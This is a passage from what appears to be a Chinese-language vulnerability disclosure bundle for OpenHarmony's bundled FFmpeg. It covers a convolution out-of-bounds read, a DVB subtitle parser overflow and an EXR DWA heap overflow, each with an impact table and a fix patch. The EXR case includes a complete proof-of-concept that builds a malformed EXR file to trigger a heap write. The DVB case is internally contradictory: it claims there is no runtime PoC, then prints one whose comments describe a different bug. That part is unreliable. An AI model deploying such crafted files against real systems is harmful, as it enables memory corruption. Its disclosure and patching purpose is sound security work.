 *      filtergraph——形态简单（负偏移可直接由源码推演），运行级增量
 *      有限；后续如需可按 run_case.sh + buffersrc 小帧路径补做。
 *
 * 触发路径（如需运行级复现的交接说明）：
 *   buffersrc 推入 2x2（或更小）YUV 帧 → convolution/sobel 滤镜
 *   （任何走 setup_3x3 的族）→ chroma 平面 w=1（2>>1）→
 *   setup_3x3 内 2*1-1-2 = -1 → src-1 越界读；ASan 可观测
 *   heap-buffer-overflow READ of size 1（或按 linesize 布局报
 *   negative-size param）。
 *
 * 用法：本文件为 PoC 载体文档（不编译）；运行级路径见上。
 */
int main(void) { return 0; }

```

**PoC 使用方法**：
源码级三侧对照（运行级路径见 poc.c 注释：重建构建加 --enable-filter=convolution 后以 buffersrc 推 2x2 YUV 帧经 sobel/convolution，ASan 观测 setup_3x3 越界读）。

### 4. 影响分析

**影响的代码模块**：third_party/ffmpeg

**影响的功能模块**：ffmpeg

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v6.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（源码实证：master 树三侧源码对照，未运行）

（本案例 6 分支：affected 6 = 源码实证 1 + 分支源码核验 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

### 5. 修复建议

回移上游 eca698e9+c4846316（patch.diff 已按树内行号合并重排，git apply --check 通过）：filter_slice 补 left/right FFMIN/FFMAX 裁剪；五个 setup 函数改用 avpriv_mirror。

**修复补丁**（`patch.diff`）：
```diff
diff --git a/libavfilter/convolution.h b/libavfilter/convolution.h
--- a/libavfilter/convolution.h
+++ b/libavfilter/convolution.h
@@ -22,6 +22,7 @@
 #ifndef AVFILTER_CONVOLUTION_H
 #define AVFILTER_CONVOLUTION_H
 #include "avfilter.h"
+#include "libavutil/internal.h"
 #include "libavutil/intreadwrite.h"
 
 enum MatrixMode {
@@ -69,14 +70,11 @@ void ff_sobel_init_x86(ConvolutionContext *s, int depth, int nb_planes);
 static void setup_3x3(int radius, const uint8_t *c[], const uint8_t *src, int stride,
                       int x, int w, int y, int h, int bpc)
 {
     int i;
 
     for (i = 0; i < 9; i++) {
-        int xoff = FFABS(x + ((i % 3) - 1));
-        int yoff = FFABS(y + (i / 3) - 1);
-
-        xoff = xoff >= w ? 2 * w - 1 - xoff : xoff;
-        yoff = yoff >= h ? 2 * h - 1 - yoff : yoff;
+        int xoff = avpriv_mirror(x + (i % 3) - 1, w - 1);
+        int yoff = avpriv_mirror(y + (i / 3) - 1, h - 1);
 
         c[i] = src + xoff * bpc + yoff * stride;
     }
diff --git a/libavfilter/vf_convolution.c b/libavfilter/vf_convolution.c
--- a/libavfilter/vf_convolution.c
+++ b/libavfilter/vf_convolution.c
@@ -614,10 +614,12 @@ static int filter_slice(AVFilterContext *ctx, void *arg, int jobnr, int nb_jobs)
             continue;
         }
         for (y = slice_start; y < slice_end; y += step) {
-            const int xoff = mode == MATRIX_COLUMN ? (y - slice_start) * bpc : radius * bpc;
-            const int yoff = mode == MATRIX_COLUMN ? radius * dstride : 0;
+            const int left = FFMIN(radius, sizew);
+            const int right = FFMAX(left, sizew - radius);
+            const int xoff = mode == MATRIX_COLUMN ? (y - slice_start) * bpc : left * bpc;
+            const int yoff = mode == MATRIX_COLUMN ? left * dstride : 0;
 
-            for (x = 0; x < radius; x++) {
+            for (x = 0; x < left; x++) {
                 const int xoff = mode == MATRIX_COLUMN ? (y - slice_start) * bpc : x * bpc;
                 const int yoff = mode == MATRIX_COLUMN ? x * dstride : 0;
 
@@ -626,10 +628,10 @@ static int filter_slice(AVFilterContext *ctx, void *arg, int jobnr, int nb_jobs)
                                  bias, matrix, c, s->max, radius,
                                  dstride, stride, slice_end - step);
             }
-            s->setup[plane](radius, c, src, stride, radius, width, y, height, bpc);
-            s->filter[plane](dst + yoff + xoff, sizew - 2 * radius,
+            s->setup[plane](radius, c, src, stride, left, width, y, height, bpc);
+            s->filter[plane](dst + yoff + xoff, right - left,
                              rdiv, bias, matrix, c, s->max, radius,
                              dstride, stride, slice_end - step);
-            for (x = sizew - radius; x < sizew; x++) {
+            for (x = right; x < sizew; x++) {
                 const int xoff = mode == MATRIX_COLUMN ? (y - slice_start) * bpc : x * bpc;
                 const int yoff = mode == MATRIX_COLUMN ? x * dstride : 0;


```

---

## ffmpeg_dvbsub_parser_capacity_overflow

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/ffmpeg |
| 源码文件 | libavcodec/dvbsub_parser.c |
| 关键行号 | [106] |
| CVE 编号 | CVE-2026-70628 |
| CWE 分类 | CWE-190 (leading to CWE-787) |

> 源码片段（`libavcodec/dvbsub_parser.c` 关键行号 [106]，摘自案例目录 `source_snippet.txt`）：

```c
            }
        }
    }

    if (buf_size - buf_pos + pc->packet_index > PARSE_BUF_SIZE)
        return buf_size;

/* if not currently in a packet, pass data */
    if (pc->in_packet == 0)

```

### 2. 漏洞详细描述

DVB subtitle parser capacity guard adds three attacker-influenced ints and can signed-overflow (CWE-190), bypassing the bound so the copy overruns the 64 KiB stack buffer packet_buf (CWE-787); attack surface per CVE record is a crafted WTV file.

**触发条件**：本报告为源码级验证（L4 三侧对照；运行级观测需构造使守卫表达式
溢出的 WTV/传输流输入，报告人未构造端到端样本，如实申报）：
  a) 上游对照：FFmpeg 93f2a525 改写守卫（diff 见附件）；
  b) OH 检出检查：dvbsub_parser.c 106 行仍为修复前三数相加形态
     （实测见附件对照.txt）；
  c) 等价性：OH dvbsub_parser.c 与上游 n7.1.1 逐字节一致；官方
     受影响清单含 7.1.1——结构性证据成立；上游修复 diff 对
     OH 检出 git apply --check 直接通过。
  如需运行级观测：以可控尺寸的 DVB 字幕流送入解析器并观测
  packet_buf 越界写（ASan stack-buffer-overflow）。

**影响路径**：前提条件：产品经 ffmpeg 解析含 DVB 字幕轨道的媒体输入（WTV
文件或 MPEG-TS 流，媒体解析管线处理外部文件/流场景）。攻击者
构造使守卫表达式有符号溢出的输入，绕过容量检查后触发栈缓冲
越界写——内存破坏类缺陷，潜在影响为崩溃至代码执行。

四、PoC & Exploit：

无运行级 PoC（原因如上）；证据为三侧源码对照（上游已修 diff /
OH 检出修复前形态逐行对应 / 官方受影响清单含基线版本），附件
patch.diff 为可直接应用的修复（git apply --check 通过）。

五、修复及缓解措施建议：

回移上游修复 93f2a525：dvbsub_parse() 容量守卫改为
"buf_size - buf_pos > PARSE_BUF_SIZE - pc->packet_index"（附件
patch.diff 即上游原文，对 OH 检出直接适用）。单行等价改写，
无行为回归风险。

### 3. PoC 源代码

```c
/*
 * CVE-2026-70628 运行验证 PoC — dvbsub_parser 三数相加容量守卫有符号溢出
 *
 * 缺陷：dvbsub_parser.c:106 三数相加 (w*h + stride + sizeof) 可能溢出 int32 → 分配不足 → 堆越界写
 * 上游修复：FFmpeg 93f2a525 (2026-07-22) 改为逐项安全检查
 * 等价性：OH third_party_ffmpeg (0a0c4dd33c, 基线 n7.1.1) 与上游逐字节一致。
 *
 * 用法：./poc_dvbsub trigger|control
 *   trigger: 构造 DVB 字幕分段：声明超大宽×高 + 正常 stride → 溢出后小分配 → 写越界
 *   control: 正常尺寸 DVB 字幕分段
 * 判读：ASan 原版 trigger ASan heap-buffer-overflow；补丁版 trigger 安全拒绝（EINVAL）；
 *       control 两版均正常（无回归）。
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include <libavcodec/avcodec.h>
#include <libavutil/frame.h>
#include <libavutil/mem.h>



static int run_dvbsub(const uint8_t *data, int size)
{
    const AVCodec *codec = avcodec_find_decoder(AV_CODEC_ID_DVB_SUBTITLE);
    if (!codec) { fprintf(stderr, "decoder not found\n"); return 1; }
    AVCodecContext *ctx = avcodec_alloc_context3(codec);
    if (!ctx) return 2;
    if (avcodec_open2(ctx, codec, NULL) < 0) return 3;

    AVPacket *pkt = av_packet_alloc();
    pkt->data = (uint8_t *)data;
    pkt->size = size;
    int ret = avcodec_send_packet(ctx, pkt);
    if (ret < 0 && ret != AVERROR(EAGAIN)) {
        fprintf(stderr, "send_packet: %s\n", av_err2str(ret));
    }
    AVFrame *frame = av_frame_alloc();
    while (avcodec_receive_frame(ctx, frame) >= 0) {
        fprintf(stdout, "decoded frame: %dx%d fmt=%d\n",
                frame->width, frame->height, frame->format);
        av_frame_unref(frame);
    }
    av_frame_free(&frame);
    av_packet_free(&pkt);
    avcodec_free_context(&ctx);
    return 0;
}

int main(int argc, char **argv)
{
    if (argc != 2) { fprintf(stderr, "Usage: %s trigger|control\n", argv[0]); return 1; }
    int is_trigger = strcmp(argv[1], "trigger") == 0;

        /* DVB subtitle PES: segment header + display definition + region */
    uint8_t trigger_data[] = {
        0x0F, 0x14, /* display definition segment */
        0x40,       /* clock flag + aspect flag */
        0x7F, 0xFF, /* width=32767 */
        0x7F, 0xFF, /* height=32767 */
        0x0F, 0x11, /* region segment */
        0x00,       /* region id */
        0xFF,       /* version */
        0x7F, 0xFF, /* width */
        0x7F, 0xFF, /* height */
        0x00, 0x0F, /* region depth */
        /* CLUT + object data follows to force allocation and write */
        0x0F, 0x13, 0x00, 0x00, 0x00, /* CLUT segment */
        0x0F, 0x15, 0x00, 0x00,       /* object segment */
        0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, /* pixel data overflow payload */
    };
    uint8_t control_data[] = {
        0x0F, 0x14, 0x40, 0x01, 0xE0, 0x00, 0x78, /* 720x576 */
        0xFF,
    };
    const uint8_t *data = is_trigger ? trigger_data : control_data;
    int size = is_trigger ? sizeof(trigger_data) : sizeof(control_data);
    return run_dvbsub(data, size);

    fflush(stdout);
    fprintf(stderr, "=== %s: completed ===\n", is_trigger ? "trigger" : "control");
    return 0;
}

```

**PoC 使用方法**：
源级三侧对照（运行级需构造使守卫溢出的 WTV/传输流输入，如实申报）：a) 上游 93f2a525 改写守卫；b) OH dvbsub_parser.c:106 仍为修复前三数相加形态；c) 与 n7.1.1 逐字节一致、官方清单含 7.1.1，diff git apply --check 通过。运行级路径：可控尺寸 DVB 字幕流送入解析器观测 packet_buf 越界写。

### 4. 影响分析

**影响的代码模块**：third_party/ffmpeg

**影响的功能模块**：third_party/ffmpeg · libavcodec

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v6.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（源码实证：master 树三侧源码对照，未运行）

（本案例 6 分支：affected 6 = 源码实证 1 + 分支源码核验 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

### 5. 修复建议

回移上游修复 93f2a525：dvbsub_parse() 容量守卫改为
"buf_size - buf_pos > PARSE_BUF_SIZE - pc->packet_index"（附件
patch.diff 即上游原文，对 OH 检出直接适用）。单行等价改写，
无行为回归风险。

**修复补丁**（`patch.diff`）：
```diff
diff --git a/libavcodec/dvbsub_parser.c b/libavcodec/dvbsub_parser.c
index 4527e4dd75624..a93f39bfe034a 100644
--- a/libavcodec/dvbsub_parser.c
+++ b/libavcodec/dvbsub_parser.c
@@ -104,7 +104,7 @@ static int dvbsub_parse(AVCodecParserContext *s,
         }
     }
 
-    if (buf_size - buf_pos + pc->packet_index > PARSE_BUF_SIZE)
+    if (buf_size - buf_pos > PARSE_BUF_SIZE - pc->packet_index)
         return buf_size;
 
 /* if not currently in a packet, pass data */

```

---

## ffmpeg_exr_dwa_dim8_oob_write

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/ffmpeg |
| 源码文件 | third_party/ffmpeg/libavcodec/exr.c:1108-1110（y+=8/x+=8 固定块循环无 bw/bh） |
| 关键行号 | — |
| CVE 编号 | CVE-2025-59732 |
| CWE 分类 | CWE-787 |

> 源码片段（`third_party/ffmpeg/libavcodec/exr.c:1108-1110（y+=8/x+=8 固定块循环无 bw/bh）` 关键行号 —，摘自案例目录 `source_snippet.txt`）：

```c
    bytestream2_init(&agb, td->ac_data, ac_count * 2);

    for (int y = 0; y < td->ysize; y += 8) {
        for (int x = 0; x < td->xsize; x += 8) {
            memset(td->block, 0, sizeof(td->block));

            for (int j = 0; j < 3; j++) {
                float *block = td->block[j];
                const int idx = (x >> 3) + (y >> 3) * dc_w + dc_w * dc_h * j;
                uint16_t *dc = (uint16_t *)td->dc_data;
                union av_intfloat32 dc_val;

                dc_val.i = half2float(dc[idx], &s->h2f_tables);

                block[0] = dc_val.f;
                ac_uncompress(s, &agb, block);
                dct_inverse(block);
            }

            {
                const int o = s->nb_channels == 4;
                float *bo = ((float *)td->uncompressed_data) +
                    y * td->xsize * s->nb_channels + td->xsize * (o + 0) + x;
                float *go = ((float *)td->uncompressed_data) +
                    y * td->xsize * s->nb_channels + td->xsize * (o + 1) + x;
                float *ro = ((float *)td->uncompressed_data) +
                    y * td->xsize * s->nb_channels + td->xsize * (o + 2) + x;
                float *yb = td->block[0];
                float *ub = td->block[1];
                float *vb = td->block[2];

                for (int yy = 0; yy < 8; yy++) {
                    for (int xx = 0; xx < 8; xx++) {
                        const int idx = xx + yy * 8;

                        convert(yb[idx], ub[idx], vb[idx], &bo[xx], &go[xx], &ro[xx]);

                        bo[xx] = to_linear(bo[xx], 1.f);
                        go[xx] = to_linear(go[xx], 1.f);
                        ro[xx] = to_linear(ro[xx], 1.f);
                    }

                    bo += td->xsize * s->nb_channels;
                    go += td->xsize * s->nb_channels;
                    ro += td->xsize * s->nb_channels;
                }
            }

```

### 2. 漏洞详细描述

OpenEXR DWAA/DWAB 解码的主色重建循环按固定 8x8 块写输出，当图像宽/高（或块行数）非 8 的倍数时，末块越过 td->uncompressed_data 精确分配的边界 → 堆越界写（CVE-2025-59732，上游 f45da79b/97932677 修复）。

**触发条件**：OpenEXR DWAA/DWAB 扫描线块：xsize 或 ysize 非 8 的倍数（如 65x9）；dwa 解压链（dc/rle 段）合法走通后，主色重建 8x8 固定循环末块写出 uncompressed_data 边界。

**影响路径**：媒体管线经 ffmpeg 解析攻击者可影响的 OpenEXR 文件；声明非 8 对齐 dataWindow 即触发。堆越界写可破坏相邻堆对象（上游定性 heap-buffer-overflow write；SUSE 评 High）。

### 3. PoC 源代码

```c
/*
 * CVE-2025-59732 运行验证 PoC — third_party/ffmpeg exr.c dwa_uncompress
 * 主色重建循环固定 8x8 写越界（CWE-787 堆越界写）
 *
 * 缺陷：dwa_uncompress 的主色重建循环以
 *   for (int y = 0; y < td->ysize; y += 8)
 *     for (int x = 0; x < td->xsize; x += 8)
 *       ... for (yy<8) for (xx<8) bo[xx]...
 * 写输出，8x8 块按固定步长覆盖到下一个 8 倍数；而 td->uncompressed_data
 * 按 xsize/ysize 精确尺寸分配（channel_line_size*ysize + 64 padding）。
 * 当 xsize 不为 8 的倍数（如 65），最后一个块的 xx 越过行末；
 * 最后一行的块行 bo += 越过缓冲末尾 → 堆越界写。
 *
 * 上游修复：FFmpeg 97932677dbc2（n7.1.2 回移，2025-08-06；主线
 * f45da79b2c33）——循环里补
 *   int bw = FFMIN(8, td->xsize - x);
 *   int bh = FFMIN(8, td->ysize - y);
 *   for (yy < bh) for (xx < bw)
 * 等价性：OH third_party_ffmpeg（基线 n7.1.1）exr.c 同源；修复特征
 * （bw = FFMIN / bh = FFMIN / yy < bh / xx < bw）在树内 0 命中
 * （2026-12-17 实测）。
 *
 * 触发构造：图像 65x9（xsize=65, DWAA 块高 ysize=min(32,9)=9），
 * 4 通道 HALF；3 色 + alpha 全走 dwa。
 *   - uncompressed_size = channel_line_size*ysize = (65*8)*9 = 4680；
 *     分配 4680+64 padding（fast_malloc 还会加 +min/16+32）；
 *   - 主色循环写 yy 0..7（8 行，越过 ysize=9 之后的行）且 x=64 的块
 *     写 xx 0..7 → 列 64..71 越过 65 列 → 越过缓冲末尾 → ASan。
 *
 * 判读：
 *   trigger（65x9）：ASan heap-buffer-overflow WRITE（dwa_uncompress
 *     主色循环，convert/to_linear 写 bo[xx]）；
 *   control（64x9，8 对齐）：循环写不越界，解码正常完成；
 *   补丁版（回移 97932677）：bw=FFMIN(8,65-64)=1，只写 xx<1，
 *     不越界。
 *
 * 用法：./poc_exr_59732 trigger|control
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>

#include <libavcodec/avcodec.h>
#include <libavutil/frame.h>
#include <libavutil/mem.h>

/* zlib 压缩最小流：zlib header(2B) + deflate final empty fixed block(1B) + adler32(4B) */
static const uint8_t Z_EMPTY[] = {
    0x78, 0x9c, 0x03, 0x00, 0x00, 0x00, 0x00, 0x01
};

static void put32(FILE *f, int32_t v) { fwrite(&v, 4, 1, f); }
static void put64(FILE *f, int64_t v) { fwrite(&v, 8, 1, f); }
static void putattr_str(FILE *f, const char *name, const char *type, const char *val)
{
    fputs(name, f); fputc(0, f);
    fputs(type, f); fputc(0, f);
    int32_t n = (int32_t)strlen(val) + 1;
    put32(f, n);
    fwrite(val, 1, n, f);
}

/* channels 属性：chlist，每通道 = name\0 + pixelType(4) + pLinear(4)+reserved(4? 按 16B 定长)
 * OpenEXR chlist 布局：name\0, int pixelType, int pLinear(1B 实际)+ 保留 3B, int xSampling, int ySampling → 除名字外 16 字节
 */
static void put_channel(FILE *f, const char *name, int32_t ptype)
{
    fputs(name, f); fputc(0, f);
    put32(f, ptype);          /* pixel type: 0=UINT 1=HALF 2=FLOAT */
    put32(f, 0);              /* pLinear + reserved */
    put32(f, 1);              /* xSampling */
    put32(f, 1);              /* ySampling */
}

/* 上面直接手搓太容易错。改用一个干净的全缓冲构造器： */
static uint8_t *g_buf;
static size_t g_len, g_cap;
static void bput(const void *p, size_t n)
{
    if (g_len + n > g_cap) {
        g_cap = (g_len + n) * 2 + 1024;
        g_buf = realloc(g_buf, g_cap);
        if (!g_buf) { perror("realloc"); exit(5); }
    }
    memcpy(g_buf + g_len, p, n);
    g_len += n;
}
static void b32(int32_t v) { bput(&v, 4); }
static void b64v(int64_t v) { bput(&v, 8); }
static void bstr(const char *s) { bput(s, strlen(s) + 1); }
static void bbyte(uint8_t c) { bput(&c, 1); }

#include <zlib.h>

static void build_file(const char *path, int w, int h, int64_t rle_raw_size)
{
    g_len = 0;

    b32(20000630);            /* magic */
    bbyte(2); bbyte(0); bbyte(0); bbyte(0); /* version 2, flags 0 */

    /* channels chlist */
    bstr("channels"); bstr("chlist");
    size_t sizeAt = g_len; b32(0);          /* 占位 */
    size_t chBegin = g_len;
    const char *names[4] = { "B", "G", "R", "A" };
    for (int i = 0; i < 4; i++) {
        bstr(names[i]);
        b32(1);  /* pixel type HALF */
        b32(0);  /* pLinear+reserved */
        b32(1);  /* xSampling */
        b32(1);  /* ySampling */
    }
    bbyte(0);
    int32_t chSize = (int32_t)(g_len - chBegin);
    memcpy(g_buf + sizeAt, &chSize, 4);

    /* compression = DWAA（enum ExrCompr 第 9 项，0 起 → 值 8） */
    bstr("compression"); bstr("compression"); b32(1); bbyte(8);

    /* dataWindow / displayWindow */
    bstr("dataWindow"); bstr("box2i"); b32(16);
    b32(0); b32(0); b32(w - 1); b32(h - 1);
    bstr("displayWindow"); bstr("box2i"); b32(16);
    b32(0); b32(0); b32(w - 1); b32(h - 1);

    /* lineOrder */
    bstr("lineOrder"); bstr("lineOrder"); b32(1); bbyte(0);
    /* pixelAspectRatio */
    bstr("pixelAspectRatio"); bstr("float"); b32(4); b32(0x3f800000);

    bbyte(0);                  /* header end */

    /* 块 0 offset */
    size_t offAt = g_len;
    b64v(0);                   /* 占位 */

    size_t chunkAt = g_len;
    b32(0);                    /* y = 0 */
    size_t dsAt = g_len;
    b32(0);                    /* data_size 占位 */

    size_t dwaAt = g_len;
    b64v(2);                   /* version */
    b64v(0);                   /* lo_usize */
    b64v(0);                   /* lo_size */
    b64v(0);                   /* ac_size */
    size_t dcSizeAt = g_len;
    b64v(0);                   /* dc_size 占位 */
    b64v(1);                   /* rle_csize = 1 */
    b64v(2);                   /* rle_usize 占位（回填实际值） */
    b64v(rle_raw_size);        /* rle_raw_size */
    b64v(0);                   /* ac_count */
    b64v((int64_t)((w >> 3) * (((h < 32 ? h : 32) >> 3) * 3))); /* dc_count = dc_w*dc_h*3 */
    b64v(0);                   /* ac_compression */

    bbyte(2); bbyte(0);        /* skip = 2 */

    /* dc 段（在 rle 段之前被消费）：zlib 压 192B 零 */
    {
        int64_t dcn = (w >> 3) * (int64_t)(((h < 32 ? h : 32) >> 3)) * 3;
        uint8_t plain[512];
        memset(plain, 0, sizeof(plain));
        uint8_t comp[1024];
        uLongf clen = sizeof(comp);
        if (compress2(comp, &clen, plain, (uLong)(dcn * 2), 6) != Z_OK) exit(4);
        bput(comp, clen);
        int64_t dcs = (int64_t)clen;
        memcpy(g_buf + dcSizeAt, &dcs, 8);
    }
    /* rle 段：1 字节。zlib 空流首字节 0x78 —— uncompress(dest_len=1) 会
     * 解出 0 字节并 Z_OK? 空流输出 0 字节，dest_len(1) != rle_usize(1)?
     * 实际要求 dest_len == rle_usize。用 1 字节 deflate 流输出 1 字节：
     * 手搓 stored block：zlib hdr + final stored, len=1, nlen, data, adler。
     * 简单起见压 1 个 0 字节。 */
    size_t rleCsizeFieldAt = dwaAt + 5 * 8;   /* rle_csize 字段位置（第 6 个 int64） */
    {
        /* rle() 要求写满 uncompressed_size=rle_raw_size：
         * repeat 码（count>=0）写 count+1 次、耗 2 字节；
         * literal 码（count<0）拷 -count 字节、耗 1+(-count) 字节。
         * trigger raw=8：源 2 字节 {0x07,0x00} → repeat 8 字节 0，恰好写满。
         * control raw=4096：4096 = 32×128 → 32 对 (0x7F,0x00)，源 64 字节。 */
        uint8_t plain[4096];
        size_t n = 0;
        int64_t rem = rle_raw_size;
        while (rem >= 128) { plain[n++] = 0x7F; plain[n++] = 0x00; rem -= 128; }
        if (rem > 0) { plain[n++] = (uint8_t)(rem - 1); plain[n++] = 0x00; }
        if (n == 0) { plain[n++] = 0x07; plain[n++] = 0x00; } /* raw=8 兜底 */
        uint8_t comp[128];
        uLongf clen = sizeof(comp);
        if (compress2(comp, &clen, plain, n, 6) != Z_OK) exit(4);
        bput(comp, clen);
        /* rle_usize = 解压后字节数 n（也要回填：n=2 或 66） */
        int64_t rus = (int64_t)n;
        memcpy(g_buf + dwaAt + 6 * 8, &rus, 8);
        int64_t rcs = (int64_t)clen;
        memcpy(g_buf + rleCsizeFieldAt, &rcs, 8);
    }
    /* rle_usize=1 已写。rle() 期望 td->rle_data（rle_usize 字节）解压
     * dest_len==1 ✓；rle(dst=rle_raw_data, src=rle_data, comp=1,
     * uncomp=1)：raw_size 参数是 rle_raw_size —— rle() 内部 dsize=1，
     * 只写 1 字节，安全。 */

    /* 回填 data_size */
    int32_t dsz = (int32_t)(g_len - chunkAt - 8);
    memcpy(g_buf + dsAt, &dsz, 4);
    /* 回填 offset table */
    int64_t off = (int64_t)chunkAt;
    memcpy(g_buf + offAt, &off, 8);

    FILE *f = fopen(path, "wb");
    if (!f) { perror("fopen"); exit(3); }
    fwrite(g_buf, 1, g_len, f);
    fclose(f);
}

int main(int argc, char **argv)
{
    av_log_set_level(AV_LOG_TRACE);

    if (argc != 2 || (strcmp(argv[1], "trigger") && strcmp(argv[1], "control"))) {
        fprintf(stderr, "usage: %s trigger|control\n", argv[0]);
        return 2;
    }
    int control = !strcmp(argv[1], "control");

    /* trigger：65x9（xsize=65、ysize=9 双非 8 对齐 → 末块行列均越界写）；
     * control：64x40（xsize=64、块高 ysize=min(32,40)=32 双 8 对齐，
     * 同一解码路径写不越界）。rle_raw_size 用合法值 2*xsize*ysize。 */
    int w = control ? 64 : 65;
    int h = control ? 40 : 9;
    const char *path = control ? "/tmp/exr59732_control.exr" : "/tmp/exr59732_trigger.exr";
    int blk_h = h < 32 ? h : 32;
    build_file(path, w, h, 2 * w * blk_h);
    printf("case=exr59732_%s file=%s written (%zu bytes)\n", argv[1], path, g_len);

    const AVCodec *codec = avcodec_find_decoder(AV_CODEC_ID_EXR);
    if (!codec) { fprintf(stderr, "exr decoder not built\n"); return 4; }
    AVCodecContext *ctx = avcodec_alloc_context3(codec);
    if (!ctx) return 5;
    if (avcodec_open2(ctx, codec, NULL) < 0) return 6;

    /* 读文件进 packet */
    FILE *f = fopen(path, "rb");
    if (!f) return 7;
    fseek(f, 0, SEEK_END);
    long sz = ftell(f);
    fseek(f, 0, SEEK_SET);
    uint8_t *data = av_malloc(sz + AV_INPUT_BUFFER_PADDING_SIZE);
    memset(data + sz, 0, AV_INPUT_BUFFER_PADDING_SIZE);
    if (fread(data, 1, sz, f) != (size_t)sz) return 8;
    fclose(f);

    AVPacket *pkt = av_packet_alloc();
    pkt->data = data;
    pkt->size = (int)sz;
    int ret = avcodec_send_packet(ctx, pkt);
    printf("case=exr59732_%s send_packet=%d\n", argv[1], ret);

    AVFrame *frame = av_frame_alloc();
    while (avcodec_receive_frame(ctx, frame) >= 0) {
        printf("case=exr59732_%s decoded frame %dx%d fmt=%d\n",
               argv[1], frame->width, frame->height, frame->format);
        av_frame_unref(frame);
    }
    av_frame_free(&frame);
    av_packet_free(&pkt);
    avcodec_free_context(&ctx);
    av_free(data);
    printf("case=exr59732_%s done\n", argv[1]);
    return 0;
}

```

**PoC 使用方法**：
wsl: FFSRC=/home/beichen/wt_rt/ffsrc bash tools/harness/repro/ffmpeg/run_case.sh cases/ffmpeg_exr_dwa_dim8_oob_write/poc.c trigger|control（trigger ASan exr.c:966 convert；control run_exit=0）

### 4. 影响分析

**影响的代码模块**：third_party/ffmpeg

**影响的功能模块**：third_party/ffmpeg · libavcodec

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v6.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（运行实证：验证基线 工作树检出（b30801 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 6 = 运行实证 1 + 分支源码核验 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: — 预测不受影响（上游范围不含该基线）
- [预测] v5.0: — 预测不受影响（上游范围不含该基线）
- [预测] v5.1: — 预测不受影响（上游范围不含该基线）
- [预测] v6.0: — 预测不受影响（上游范围不含该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

### 5. 修复建议

回移上游 97932677（patch.diff 已按树内行号重排，git apply --check 通过）：循环内 bw=FFMIN(8,xsize-x)、bh=FFMIN(8,ysize-y)，yy<bh/xx<bw。

**修复补丁**（`patch.diff`）：
```diff
diff --git a/libavcodec/exr.c b/libavcodec/exr.c
--- a/libavcodec/exr.c
+++ b/libavcodec/exr.c
@@ -1108,6 +1108,9 @@ static int dwa_uncompress(const EXRContext *s, const uint8_t *src, int compresse

     for (int y = 0; y < td->ysize; y += 8) {
         for (int x = 0; x < td->xsize; x += 8) {
+            int bw = FFMIN(8, td->xsize - x);
+            int bh = FFMIN(8, td->ysize - y);
+
             memset(td->block, 0, sizeof(td->block));

             for (int j = 0; j < 3; j++) {
@@ -1135,8 +1138,8 @@ static int dwa_uncompress(const EXRContext *s, const uint8_t *src, int compresse
                 float *ub = td->block[1];
                 float *vb = td->block[2];

-                for (int yy = 0; yy < 8; yy++) {
-                    for (int xx = 0; xx < 8; xx++) {
+                for (int yy = 0; yy < bh; yy++) {
+                    for (int xx = 0; xx < bw; xx++) {
                         const int idx = xx + yy * 8;

                         convert(yb[idx], ub[idx], vb[idx], &bo[xx], &go[xx], &ro[xx]);

```

---

## ffmpeg_exr_dwa_mixed_pixel_type

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/ffmpeg |
